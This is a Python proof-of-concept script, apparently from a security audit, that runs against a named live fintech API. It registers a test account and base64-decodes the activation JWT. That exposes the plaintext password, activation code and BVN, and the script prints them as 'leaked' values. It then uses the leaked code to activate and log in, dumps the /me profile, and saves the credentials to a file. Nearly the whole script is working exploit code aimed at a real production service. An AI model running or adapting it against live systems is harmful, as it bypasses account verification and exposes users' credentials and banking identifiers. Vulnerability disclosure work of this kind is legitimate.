import json, time, urllib.request, urllib.error, base64

API="https://fintserver.onrender.com/api/v1"; ORIGIN="https://www.fintrage.com.ng"
TS=int(time.time()); EMAIL=f"qa-audit-{TS}@example.com"; PHONE="+23490"+str(TS)[-8:]
PW="Fintrage2024!"   # passes: upper, number, special, >=6
PNG="iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=="

def req(method,path,payload=None,cookie=None):
    h={"Origin":ORIGIN}
    data=None
    if payload is not None:
        data=json.dumps(payload).encode(); h["Content-Type"]="application/json"
    if cookie: h["Cookie"]=cookie
    r=urllib.request.Request(f"{API}/{path}",data=data,method=method,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=30) as resp:
            return resp.status,dict(resp.headers),resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code,dict(e.headers),e.read().decode()
    except Exception as e:
        return -1,{},str(e)

reg={"fullName":"QA Audit Test Account","email":EMAIL,"gender":"Male","natureOfWork":"employed",
 "placeOfWork":"QA Audit","dateOfBirth":"01/01/1990","phoneNumber":PHONE,"address":"1 QA Street",
 "city":"Lagos","state":"Lagos","country":"Nigeria","postalCode":"100001","password":PW,
 "bvn":"00000000000","idCard":"data:image/png;base64,"+PNG}

print("STEP 1 — register", EMAIL)
c,_,r=req("POST","registration",reg); print("  HTTP",c, r[:120])
tok=json.loads(r)["activationToken"]

print("\nSTEP 2 — decode activation token (no key needed)")
pad=lambda s:s+"="*(-len(s)%4)
pl=json.loads(base64.urlsafe_b64decode(pad(tok.split(".")[1])))
print("  leaked password:",repr(pl["user"]["password"]))
print("  leaked code    :",pl["activationCode"])
print("  leaked BVN     :",pl["user"]["bvn"])

print("\nSTEP 3 — activate using leaked code")
c,_,r=req("POST","activate-user",{"activation_token":tok,"activation_code":pl["activationCode"]})
print("  HTTP",c,r[:150])

print("\nSTEP 4 — login")
c,h,r=req("POST","login",{"identifier":EMAIL,"password":PW})
print("  HTTP",c,r[:150])
sc=h.get("Set-Cookie","")
cookie="; ".join(x.split(";")[0].strip() for x in sc.split(",") if "=" in x)
print("  cookies:",cookie[:160] or "(none)")

print("\nSTEP 5 — GET /me (what an attacker now sees)")
c,h,r=req("GET","me",cookie=cookie)
print("  HTTP",c)
try: print(json.dumps(json.loads(r),indent=2)[:1200])
except: print(r[:400])

json.dump({"email":EMAIL,"phone":PHONE,"password":PW,"token":tok},open("/tmp/opencode/demo/live_account.json","w"))
print("\nsaved live_account.json")
